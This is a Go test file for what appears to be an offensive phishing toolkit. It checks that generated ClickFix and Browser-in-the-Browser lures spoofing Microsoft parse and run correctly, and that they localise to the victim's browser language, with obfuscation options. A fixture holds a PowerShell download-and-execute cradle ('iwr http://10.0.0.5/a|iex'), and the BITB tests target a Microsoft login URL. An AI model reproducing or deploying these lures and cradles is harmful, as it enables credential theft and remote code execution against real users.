package webweapon

// The auto-mode language script is the one part of this feature that does not run in
// Go: it runs in the VICTIM's browser, and a stray character there means the page
// silently stays English (or throws and leaves the clipboard primer unexecuted).
// Reading it is not verification.
//
// So these tests do two things with `node`, when it is on PATH:
//
//  1. parse the <script> block of every brand × language × mode combination, which is
//     a full-grammar check of the generated document, and
//  2. EXECUTE the shipped l10n script against a stub DOM and assert the actual
//     substitutions for a German, a Brazilian-Portuguese and an unsupported browser.
//
// The EXECUTION check is the one that matters: it is the difference between "the code looks
// right" and "a de-AT browser gets German".

import (
	"encoding/json"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"strings"
	"testing"
)

var lureScriptRe = regexp.MustCompile(`(?is)<script>(.*?)</script>`)

func nodeBin(t *testing.T) string {
	t.Helper()
	p, err := exec.LookPath("node")
	if err != nil {
		t.Skip("node not on PATH; skipping the JavaScript grammar/behaviour checks")
	}
	return p
}

// TestLureScriptParses feeds every generated script block to node's parser. A fixed
// language, auto mode and an embedded payload all change that block, so the matrix
// covers each of them.
func TestLureScriptParses(t *testing.T) {
	node := nodeBin(t)
	dir := t.TempDir()

	langs := append(LocaleKeys(), langAuto, "")
	n := 0
	for _, brand := range ThemeKeys() {
		for _, lang := range langs {
			for _, preview := range []bool{false, true} {
				o := ClickFixOptions{
					Command: `powershell -nop -c "iwr http://10.0.0.5/a|iex"`,
					Brand:   brand, Lang: lang, OS: "windows", Preview: preview,
				}
				page, err := ClickFix(o)
				if err != nil {
					t.Fatalf("%s/%s: %v", brand, lang, err)
				}
				m := lureScriptRe.FindSubmatch(page)
				if m == nil {
					t.Fatalf("%s/%s: no script block in the page", brand, lang)
				}
				f := filepath.Join(dir, "s.js")
				if err := os.WriteFile(f, m[1], 0o600); err != nil {
					t.Fatal(err)
				}
				out, err := exec.Command(node, "--check", f).CombinedOutput()
				if err != nil {
					t.Errorf("%s/%s/preview=%v: the lure's JavaScript does not parse: %s",
						brand, lang, preview, out)
				}
				n++
			}
		}
	}
	t.Logf("parsed %d script blocks", n)
}

// TestBITBScriptParses does the same for the BITB lure: its window mechanics are the
// one part that runs on the victim's machine, and a syntax error means a dead window.
func TestBITBScriptParses(t *testing.T) {
	node := nodeBin(t)
	dir := t.TempDir()
	n := 0
	for _, ck := range []ChromeKind{ChromeWindows, ChromeMac, ChromeAuto} {
		for _, mode := range []string{"", "light", "dark", "auto"} {
			for _, obf := range []BITBObf{BITBObfNone, BITBObfRevB64, BITBObfCharCode} {
				for _, preview := range []bool{false, true} {
					o := BITBOptions{
						TargetURL: "https://login.microsoftonline.com/common/oauth2/v2.0/authorize?x=1",
						Chrome:    ck, ChromeMode: mode, Obfuscate: obf, Preview: preview,
						Lang: "de", AutoOpen: true,
					}
					page, err := BITB(o)
					if err != nil {
						t.Fatalf("%s/%s/%s: %v", ck, mode, obf, err)
					}
					m := lureScriptRe.FindSubmatch(page)
					if m == nil {
						t.Fatalf("%s/%s/%s: no script block", ck, mode, obf)
					}
					f := filepath.Join(dir, "b.js")
					if err := os.WriteFile(f, m[1], 0o600); err != nil {
						t.Fatal(err)
					}
					if out, err := exec.Command(node, "--check", f).CombinedOutput(); err != nil {
						t.Errorf("%s/%s/%s/preview=%v: BITB JavaScript does not parse: %s",
							ck, mode, obf, preview, out)
					}
					n++
				}
			}
		}
	}
	t.Logf("parsed %d BITB script blocks", n)
}

// TestAutoModeSwapExecutes runs the shipped language script against a stub DOM. This
// is the functional proof that "follow the victim's browser" actually works — and
// that an unsupported language leaves the English page alone instead of blanking it.
func TestAutoModeSwapExecutes(t *testing.T) {
	node := nodeBin(t)

	o := ClickFixOptions{Command: "calc.exe", Brand: BrandMicrosoft, Lang: langAuto, OS: "windows"}
	script, err := l10nJS(o)
	if err != nil {
		t.Fatal(err)
	}
	if script == "" {
		t.Fatal("auto mode produced no language script")
	}

	type result struct {
		Lang, Title, Heading, Subtext, Steps, Footer, Btn, Badge string
		Msgs                                                     []string
	}
	run := func(langs []string) result {
		t.Helper()
		ls, _ := json.Marshal(langs)
		harness := `
var MSGS=["EN msg 1","EN msg 2","EN msg 3","EN msg 4"];
var els={heading:{innerHTML:"EN heading"},subtext:{innerHTML:"EN subtext"},
         steps:{innerHTML:"EN steps"},footer:{innerHTML:"EN footer"}};
var byId={btn:{textContent:"EN button"},badge:{textContent:"Copied!"}};
globalThis.window=globalThis;
// Node 21+ ships its OWN read-only navigator (userAgent, language), and a plain
// assignment to it is silently IGNORED — which made the first version of this test
// exercise node's own en-US instead of the stub. defineProperty is required.
Object.defineProperty(globalThis,"navigator",{value:{languages:` + string(ls) + `},configurable:true,writable:true});
globalThis.document={title:"EN title",documentElement:{lang:"en"},
  querySelector:function(sel){var m=/data-l10n="([^"]+)"/.exec(sel);return m?(els[m[1]]||null):null;},
  getElementById:function(id){return byId[id]||null;}};
` + script + `
console.log(JSON.stringify({Lang:document.documentElement.lang,Title:document.title,
  Heading:els.heading.innerHTML,Subtext:els.subtext.innerHTML,Steps:els.steps.innerHTML,
  Footer:els.footer.innerHTML,Btn:byId.btn.textContent,Badge:byId.badge.textContent,Msgs:MSGS}));
`
		f := filepath.Join(t.TempDir(), "h.js")
		if err := os.WriteFile(f, []byte(harness), 0o600); err != nil {
			t.Fatal(err)
		}
		out, err := exec.Command(node, f).CombinedOutput()
		if err != nil {
			t.Fatalf("the language script threw: %s", out)
		}
		var r result
		if err := json.Unmarshal(out, &r); err != nil {
			t.Fatalf("harness output %q: %v", out, err)
		}
		return r
	}

	// A German browser — including a regional variant, which is the common case.
	de := run([]string{"de-AT", "de", "en-US"})
	if de.Lang != "de" {
		t.Errorf("html lang = %q, want de", de.Lang)
	}
	for field, got := range map[string]string{
		"title": de.Title, "heading": de.Heading, "subtext": de.Subtext,
		"steps": de.Steps, "footer": de.Footer, "button": de.Btn, "badge": de.Badge,
	} {
		if strings.HasPrefix(got, "EN ") || got == "Copied!" {
			t.Errorf("%s was not swapped: %q", field, got)
		}
	}
	if !strings.Contains(de.Steps, "Strg + V") {
		t.Errorf("the German steps lack the locale key name: %q", de.Steps)
	}
	if de.Badge != "Kopiert!" {
		t.Errorf("badge = %q, want Kopiert! (Microsoft's template exclaims)", de.Badge)
	}
	if de.Heading != "Sicherheitsüberprüfung" {
		t.Errorf("heading = %q, want Microsoft's authored German copy", de.Heading)
	}
	if len(de.Msgs) != 4 || strings.HasPrefix(de.Msgs[0], "EN ") {
		t.Errorf("the progress messages were not swapped: %v", de.Msgs)
	}

	// A regional tag whose base language we carry.
	pt := run([]string{"pt-BR"})
	if pt.Lang != "pt" || !strings.Contains(pt.Steps, "Executar") {
		t.Errorf("pt-BR did not resolve to Portuguese: lang=%q steps=%q", pt.Lang, pt.Steps)
	}

	// A language we do not carry must leave the English page EXACTLY as it is —
	// a half-swapped or blanked page is worse than an untranslated one.
	ja := run([]string{"ja-JP", "ko"})
	want := result{Lang: "en", Title: "EN title", Heading: "EN heading", Subtext: "EN subtext",
		Steps: "EN steps", Footer: "EN footer", Btn: "EN button", Badge: "Copied!",
		Msgs: []string{"EN msg 1", "EN msg 2", "EN msg 3", "EN msg 4"}}
	if ja.Lang != want.Lang || ja.Title != want.Title || ja.Heading != want.Heading ||
		ja.Steps != want.Steps || ja.Btn != want.Btn || ja.Badge != want.Badge ||
		len(ja.Msgs) != 4 || ja.Msgs[0] != want.Msgs[0] {
		t.Errorf("an unsupported language disturbed the English page: %+v", ja)
	}

	// Older browsers expose only navigator.language. The script falls back to it,
	// which is why it is read at all.
	f := filepath.Join(t.TempDir(), "o.js")
	one := `
var MSGS=["a","b","c","d"];
var els={heading:{innerHTML:"EN"},subtext:{innerHTML:"EN"},steps:{innerHTML:"EN"},footer:{innerHTML:"EN"}};
var byId={btn:{textContent:"EN"},badge:{textContent:"EN"}};
globalThis.window=globalThis;
Object.defineProperty(globalThis,"navigator",{value:{language:"fr-CH"},configurable:true,writable:true});
globalThis.document={title:"EN",documentElement:{lang:"en"},
  querySelector:function(sel){var m=/data-l10n="([^"]+)"/.exec(sel);return m?(els[m[1]]||null):null;},
  getElementById:function(id){return byId[id]||null;}};
` + script + `
console.log(document.documentElement.lang+"|"+els.steps.innerHTML);
`
	if err := os.WriteFile(f, []byte(one), 0o600); err != nil {
		t.Fatal(err)
	}
	out, err := exec.Command(node, f).CombinedOutput()
	if err != nil {
		t.Fatalf("navigator.language fallback threw: %s", out)
	}
	got := strings.TrimSpace(string(out))
	if !strings.HasPrefix(got, "fr|") || !strings.Contains(got, "boîte de dialogue Exécuter") {
		t.Errorf("navigator.language fallback did not localise: %q", got)
	}
}
